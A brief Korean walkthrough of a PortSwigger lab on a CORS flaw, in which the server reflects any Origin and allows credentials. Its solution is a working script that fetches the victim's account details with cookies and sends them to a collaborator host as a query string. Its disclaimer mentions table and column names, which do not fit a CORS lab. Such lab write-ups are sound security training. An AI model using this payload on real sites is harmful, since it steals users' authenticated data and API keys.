# Origin을 그대로 반사하는 기본 CORS 취약점

- 원문: [Lab](https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack)
- 난이도: 🟢 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

Origin을 그대로 반사 + credentials 허용. 인증된 API 키를 탈취.

## 풀이

```
<script>
fetch('https://VICTIM/accountDetails',{credentials:'include'})
 .then(r=>r.text()).then(d=>location='https://COLLABORATOR/?'+encodeURIComponent(d));
</script>
```

## 포인트

- ACAO 반사 + ACAC:true면 어떤 사이트든 인증 응답을 읽는다.
